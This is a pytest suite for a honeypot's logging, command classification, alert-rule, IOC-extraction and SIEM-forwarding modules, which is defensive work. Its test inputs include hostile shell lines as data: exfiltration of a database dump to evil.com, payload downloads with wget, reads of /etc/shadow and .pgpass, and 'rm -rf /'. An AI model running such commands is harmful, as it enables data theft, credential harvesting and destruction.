# ============================================================
#  tests/test_module5.py  —  Module 5 Test Suite
#  Adaptive Generative AI Honeypot  |  Module 5
#  Run with:  pytest tests/test_module5.py -v
# ============================================================

import sys, os, json, tempfile, shutil
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

import pytest


# ── Event Logger Tests ────────────────────────────────────

class TestEventLogger:

    def setup_method(self):
        self.tmpdir = tempfile.mkdtemp()
        import honeypot_logging.event_logger as el
        el.LOG_JSON_FILE = os.path.join(self.tmpdir, "events.json")
        el.LOG_FILE      = os.path.join(self.tmpdir, "honeypot.log")

    def teardown_method(self):
        shutil.rmtree(self.tmpdir, ignore_errors=True)

    def _events(self):
        import honeypot_logging.event_logger as el
        path = el.LOG_JSON_FILE
        if not os.path.isfile(path):
            return []
        return [json.loads(l) for l in open(path).readlines() if l.strip()]

    def test_log_connection_writes_event(self):
        from honeypot_logging.event_logger import log_connection
        log_connection("SSH", "SES001", "1.2.3.4", 2222, "ubuntu_server")
        events = self._events()
        assert any(e["event_type"] == "connection" for e in events)

    def test_log_connection_has_schema_version(self):
        from honeypot_logging.event_logger import log_connection
        log_connection("SSH", "SES001", "1.2.3.4", 2222)
        events = self._events()
        assert events[0]["schema_version"] == "1.0"

    def test_log_auth_attempt(self):
        from honeypot_logging.event_logger import log_auth_attempt
        log_auth_attempt("SSH", "SES001", "1.2.3.4", "root", "password123")
        events = self._events()
        assert any(e["event_type"] == "auth_attempt" for e in events)
        assert any(e.get("username") == "root" for e in events)

    def test_log_command_writes_classification(self):
        from honeypot_logging.event_logger import log_command
        log_command("SSH", "SES001", "1.2.3.4", "whoami", "root",
                    threat_score=5, lure_triggered=False)
        events = self._events()
        cmd_events = [e for e in events if e["event_type"] == "command"]
        assert len(cmd_events) > 0
        assert "classification" in cmd_events[0]

    def test_log_command_detects_exfil(self):
        from honeypot_logging.event_logger import log_command
        log_command("SSH", "SES001", "1.2.3.4",
                    "pg_dump appdb | curl -T - http://evil.com", "",
                    threat_score=30)
        events = self._events()
        exfil = [e for e in events if e.get("event_type") == "exfil_attempt"]
        assert len(exfil) > 0

    def test_log_command_detects_cred_harvest(self):
        from honeypot_logging.event_logger import log_command
        log_command("SSH", "SES001", "1.2.3.4",
                    "cat /etc/shadow", "Permission denied",
                    threat_score=15)
        events = self._events()
        cred = [e for e in events if e.get("event_type") == "cred_harvest"]
        assert len(cred) > 0

    def test_log_disconnect(self):
        from honeypot_logging.event_logger import log_disconnect
        log_disconnect("SSH", "SES001", "1.2.3.4", 45.2,
                       threat_score=30, flagged=False)
        events = self._events()
        assert any(e["event_type"] == "disconnect" for e in events)

    def test_stream_hook_fires(self):
        from honeypot_logging.event_logger import register_stream_hook, log_connection
        received = []
        register_stream_hook(lambda e: received.append(e))
        log_connection("SSH", "SES_HOOK", "9.9.9.9", 22)
        assert any(e.get("session_id") == "SES_HOOK" for e in received)

    def test_log_ioc_detected(self):
        from honeypot_logging.event_logger import log_ioc_detected
        log_ioc_detected("SES001", "1.2.3.4", "ipv4", "203.0.113.99", "high")
        events = self._events()
        assert any(e["event_type"] == "ioc_detected" for e in events)


# ── Command Classification Tests ──────────────────────────

class TestCommandClassification:

    def test_classify_whoami(self):
        from honeypot_logging.event_logger import classify_command, CommandClass
        assert classify_command("whoami") == CommandClass.RECONNAISSANCE

    def test_classify_wget(self):
        from honeypot_logging.event_logger import classify_command, CommandClass
        assert classify_command("wget http://evil.com/shell.sh") == CommandClass.EXECUTION

    def test_classify_crontab(self):
        from honeypot_logging.event_logger import classify_command, CommandClass
        assert classify_command("crontab -e") == CommandClass.PERSISTENCE

    def test_classify_ssh(self):
        from honeypot_logging.event_logger import classify_command, CommandClass
        assert classify_command("ssh user@10.0.0.2") == CommandClass.LATERAL_MOVEMENT

    def test_classify_pg_dump(self):
        from honeypot_logging.event_logger import classify_command, CommandClass
        assert classify_command("pg_dump appdb > backup.sql") == CommandClass.EXFILTRATION

    def test_classify_rm_rf(self):
        from honeypot_logging.event_logger import classify_command, CommandClass
        assert classify_command("rm -rf /") == CommandClass.IMPACT

    def test_classify_cat_pgpass(self):
        from honeypot_logging.event_logger import classify_command, CommandClass
        assert classify_command("cat /home/user/.pgpass") == CommandClass.CREDENTIAL_ACCESS

    def test_classify_nmap(self):
        from honeypot_logging.event_logger import classify_command, CommandClass
        assert classify_command("nmap -sV 10.0.0.1") == CommandClass.DISCOVERY

    def test_classify_unknown(self):
        from honeypot_logging.event_logger import classify_command, CommandClass
        assert classify_command("clear") == CommandClass.UNKNOWN

    def test_is_exfil_wget(self):
        from honeypot_logging.event_logger import is_exfil_attempt
        assert is_exfil_attempt("wget http://evil.com --post-file data.txt")

    def test_is_exfil_pg_dump(self):
        from honeypot_logging.event_logger import is_exfil_attempt
        assert is_exfil_attempt("pg_dump mydb > backup.sql")

    def test_is_not_exfil(self):
        from honeypot_logging.event_logger import is_exfil_attempt
        assert not is_exfil_attempt("ls -la")

    def test_is_cred_shadow(self):
        from honeypot_logging.event_logger import is_cred_harvest
        assert is_cred_harvest("cat /etc/shadow")

    def test_is_cred_pgpass(self):
        from honeypot_logging.event_logger import is_cred_harvest
        assert is_cred_harvest("cat /home/dbadmin/.pgpass")

    def test_is_not_cred(self):
        from honeypot_logging.event_logger import is_cred_harvest
        assert not is_cred_harvest("ls /etc")


# ── Alert Rule Engine Tests ───────────────────────────────

class TestAlertRuleEngine:

    def _engine(self):
        from honeypot_logging.alert_rules import AlertRuleEngine
        # Use engine with no file (uses defaults)
        return AlertRuleEngine(rules_file="/nonexistent/path.yaml")

    def test_default_rules_loaded(self):
        eng = self._engine()
        assert eng.rule_count() >= 10

    def test_list_rules_returns_dicts(self):
        eng = self._engine()
        rules = eng.list_rules()
        assert isinstance(rules, list)
        for r in rules:
            assert "id" in r and "name" in r and "severity" in r

    def test_rule_fires_on_high_score(self):
        eng   = self._engine()
        fired = []
        eng.register_callback(lambda a: fired.append(a))
        event = {
            "event_type":   "command",
            "command":      "whoami",
            "threat_score": 75,
            "session_id":   "TST",
            "ip":           "1.2.3.4",
        }
        alerts = eng.evaluate(event)
        assert len(alerts) > 0
        assert any(a["rule_id"] == "R001" for a in alerts)

    def test_rule_fires_on_lure(self):
        eng   = self._engine()
        event = {
            "event_type":     "command",
            "command":        "cat /etc/shadow",
            "threat_score":   15,
            "lure_triggered": True,
            "session_id":     "TST",
            "ip":             "1.2.3.4",
        }
        alerts = eng.evaluate(event)
        assert any(a["rule_id"] == "R002" for a in alerts)

    def test_rule_fires_on_exfil(self):
        eng   = self._engine()
        event = {
            "event_type":    "command",
            "command":       "pg_dump appdb",
            "threat_score":  30,
            "exfil_attempt": True,
            "session_id":    "TST",
            "ip":            "1.2.3.4",
        }
        alerts = eng.evaluate(event)
        assert any(a["rule_id"] == "R010" for a in alerts)

    def test_rule_fires_on_wget(self):
        eng   = self._engine()
        event = {
            "event_type":  "command",
            "command":     "wget http://evil.com/shell.sh",
            "threat_score": 20,
            "session_id":  "TST",
            "ip":          "1.2.3.4",
        }
        alerts = eng.evaluate(event)
        assert any(a["rule_id"] == "R005" for a in alerts)

    def test_rule_fires_on_wp_admin_http(self):
        eng   = self._engine()
        event = {
            "event_type": "http_request",
            "path":       "/wp-admin/",
            "method":     "GET",
            "session_id": "TST",
            "ip":         "1.2.3.4",
        }
        alerts = eng.evaluate(event)
        assert any(a["rule_id"] == "R017" for a in alerts)

    def test_disabled_rule_does_not_fire(self):
        eng = self._engine()
        eng.disable_rule("R001")
        event = {
            "event_type":   "command",
            "command":      "ls",
            "threat_score": 99,
            "session_id":   "TST",
            "ip":           "1.2.3.4",
        }
        alerts = eng.evaluate(event)
        assert not any(a["rule_id"] == "R001" for a in alerts)
        eng.enable_rule("R001")

    def test_acknowledge_alert(self):
        eng   = self._engine()
        event = {
            "event_type":   "command",
            "command":      "ls",
            "threat_score": 80,
            "session_id":   "ACK_TEST",
            "ip":           "1.2.3.4",
        }
        eng.evaluate(event)
        result = eng.acknowledge("R001", "ACK_TEST")
        assert result

    def test_get_alerts_by_severity(self):
        eng   = self._engine()
        event = {
            "event_type":   "command",
            "command":      "wget http://evil.com",
            "threat_score": 20,
            "session_id":   "SEV_TST",
            "ip":           "1.2.3.4",
        }
        eng.evaluate(event)
        alerts = eng.get_alerts(severity="critical")
        assert all(a["severity"] == "critical" for a in alerts)


# ── IOC Extractor Tests ───────────────────────────────────

class TestIOCExtractor:

    def test_extract_public_ipv4(self):
        from honeypot_logging.ioc_extractor import extract_from_command
        result = extract_from_command(
            "wget http://203.0.113.99/shell.sh", "SES001"
        )
        ips = [i["value"] for i in result["iocs"] if i["ioc_type"] == "ipv4"]
        assert "203.0.113.99" in ips

    def test_private_ip_excluded(self):
        from honeypot_logging.ioc_extractor import extract_from_command
        result = extract_from_command("ping 192.168.1.1", "SES001")
        ips = [i["value"] for i in result["iocs"] if i["ioc_type"] == "ipv4"]
        assert "192.168.1.1" not in ips

    def test_extract_url(self):
        from honeypot_logging.ioc_extractor import extract_from_command
        result = extract_from_command(
            "curl https://evil.example.com/payload", "SES001"
        )
        urls = [i["value"] for i in result["iocs"] if i["ioc_type"] == "url"]
        assert any("evil.example.com" in u for u in urls)

    def test_extract_cve(self):
        from honeypot_logging.ioc_extractor import extract_from_command
        result = extract_from_command("echo CVE-2021-44228", "SES001")
        cves = [i["value"] for i in result["iocs"] if i["ioc_type"] == "cve"]
        assert "CVE-2021-44228" in cves

    def test_mitre_for_whoami(self):
        from honeypot_logging.ioc_extractor import extract_from_command
        result = extract_from_command("whoami", "SES001")
        tids = [t["technique_id"] for t in result["mitre"]]
        assert "T1033" in tids

    def test_mitre_for_wget(self):
        from honeypot_logging.ioc_extractor import extract_from_command
        result = extract_from_command("wget http://evil.com", "SES001")
        tids = [t["technique_id"] for t in result["mitre"]]
        assert "T1105" in tids

    def test_cred_file_detected(self):
        from honeypot_logging.ioc_extractor import extract_from_command
        result = extract_from_command(
            "cat /home/dbadmin/.pgpass", "SES001"
        )
        assert ".pgpass" in result["cred_files"]

    def test_has_indicators_flag(self):
        from honeypot_logging.ioc_extractor import extract_from_command
        result = extract_from_command("whoami", "SES001")
        assert result["has_indicators"]

    def test_ioc_record_has_id(self):
        from honeypot_logging.ioc_extractor import extract_from_command
        result = extract_from_command(
            "wget http://203.0.113.50/x", "SES001"
        )
        for ioc in result["iocs"]:
            assert "ioc_id" in ioc
            assert len(ioc["ioc_id"]) == 12

    def test_top_techniques_aggregation(self):
        from honeypot_logging.ioc_extractor import top_techniques

        class FakeCmd:
            def __init__(self, cmd):
                self.command = cmd
                self.response = ""

        class FakeSession:
            def __init__(self, sid, cmds):
                self.id           = sid
                self.ip           = "1.2.3.4"
                self.protocol     = "SSH"
                self.persona_name = "ubuntu_server"
                self.threat_score = 0
                self.flagged      = False
                self.lure_triggers= []
                self.auth_attempts= []
                self.commands     = [FakeCmd(c) for c in cmds]
                self._end         = None
            def duration(self): return 60.0
            def summary(self): return {
                "skill_level": "beginner", "tool_guess": None
            }

        sessions = [
            FakeSession("A", ["whoami", "id", "uname -a"]),
            FakeSession("B", ["whoami", "cat /etc/passwd"]),
        ]
        techs = top_techniques(sessions)
        assert len(techs) > 0
        assert techs[0]["count"] >= 2   # T1033 seen in both sessions


# ── SIEM Forwarder Tests ──────────────────────────────────

class TestSIEMForwarder:

    def test_siem_manager_starts(self):
        from siem.siem_forwarder import SIEMManager
        mgr = SIEMManager()
        assert mgr.forwarder_count() == 0

    def test_add_forwarder(self):
        from siem.siem_forwarder import SIEMManager, SyslogForwarder
        mgr = SIEMManager()
        mgr.add(SyslogForwarder())
        assert mgr.forwarder_count() == 1

    def test_stats_returns_list(self):
        from siem.siem_forwarder import SIEMManager, SyslogForwarder
        mgr = SIEMManager()
        mgr.add(SyslogForwarder())
        stats = mgr.stats()
        assert isinstance(stats, list)
        assert stats[0]["forwarder"] == "syslog"

    def test_webhook_disabled_when_no_url(self):
        from siem.siem_forwarder import WebhookForwarder
        fwd = WebhookForwarder(url="")
        result = fwd.send({"event_type": "test"})
        assert result is False

    def test_syslog_format_message(self):
        from siem.siem_forwarder import SyslogForwarder
        fwd = SyslogForwarder()
        msg = fwd._format_message({
            "event_type":   "command",
            "severity":     "high",
            "session_id":   "ABC",
            "ip":           "1.2.3.4",
            "command":      "whoami",
            "threat_score": 20,
        })
        assert isinstance(msg, bytes)
        assert b"ai-honeypot" in msg
        assert b"COMMAND" in msg

    def test_elasticsearch_disabled_without_server(self):
        from siem.siem_forwarder import ElasticsearchForwarder
        fwd = ElasticsearchForwarder(host="http://localhost:19200")
        fwd.enabled = True
        result = fwd.send({"event_type": "test"})
        assert result is False   # no server → False

    def test_forwarder_base_stats(self):
        from siem.siem_forwarder import SyslogForwarder
        fwd = SyslogForwarder()
        s = fwd.stats()
        assert s["sent"]   == 0
        assert s["errors"] >= 0
        assert s["forwarder"] == "syslog"


# ── Event Pipeline Integration Tests ─────────────────────

class TestEventPipeline:

    def setup_method(self):
        self.tmpdir = tempfile.mkdtemp()
        import honeypot_logging.event_logger as el
        el.LOG_JSON_FILE = os.path.join(self.tmpdir, "events.json")
        el.LOG_FILE      = os.path.join(self.tmpdir, "honeypot.log")

    def teardown_method(self):
        shutil.rmtree(self.tmpdir, ignore_errors=True)

    def test_pipeline_command_writes_log(self):
        from honeypot_logging.event_pipeline import EventPipeline
        import honeypot_logging.event_logger as el
        el.LOG_JSON_FILE = os.path.join(self.tmpdir, "events.json")
        p = EventPipeline()
        p.command("SSH", "SES001", "1.2.3.4", "whoami", "root",
                  threat_score=5, persona="ubuntu_server")
        events = [json.loads(l) for l in
                  open(el.LOG_JSON_FILE).readlines() if l.strip()]
        assert any(e["event_type"] == "command" for e in events)

    def test_pipeline_connection(self):
        from honeypot_logging.event_pipeline import EventPipeline
        import honeypot_logging.event_logger as el
        el.LOG_JSON_FILE = os.path.join(self.tmpdir, "events.json")
        p = EventPipeline()
        p.connection("SSH", "SES002", "2.2.2.2", 2222, "ubuntu_server")
        events = [json.loads(l) for l in
                  open(el.LOG_JSON_FILE).readlines() if l.strip()]
        assert any(e["event_type"] == "connection" for e in events)

    def test_pipeline_stats(self):
        from honeypot_logging.event_pipeline import EventPipeline
        p = EventPipeline()
        stats = p.pipeline_stats()
        assert "alert_rules" in stats
        assert "siem_forwarders" in stats
        assert stats["alert_rules"] >= 10

    def test_pipeline_http_request_evaluates_rules(self):
        from honeypot_logging.event_pipeline import EventPipeline
        from honeypot_logging.alert_rules    import AlertRuleEngine
        import honeypot_logging.event_logger as el
        el.LOG_JSON_FILE = os.path.join(self.tmpdir, "events.json")
        fired = []
        p = EventPipeline()
        p.command("HTTP", "SES003", "3.3.3.3",
                  "GET /wp-admin/", "",
                  threat_score=0, persona="wordpress_site")
        # No assertion on alert firing here — just ensure no crash
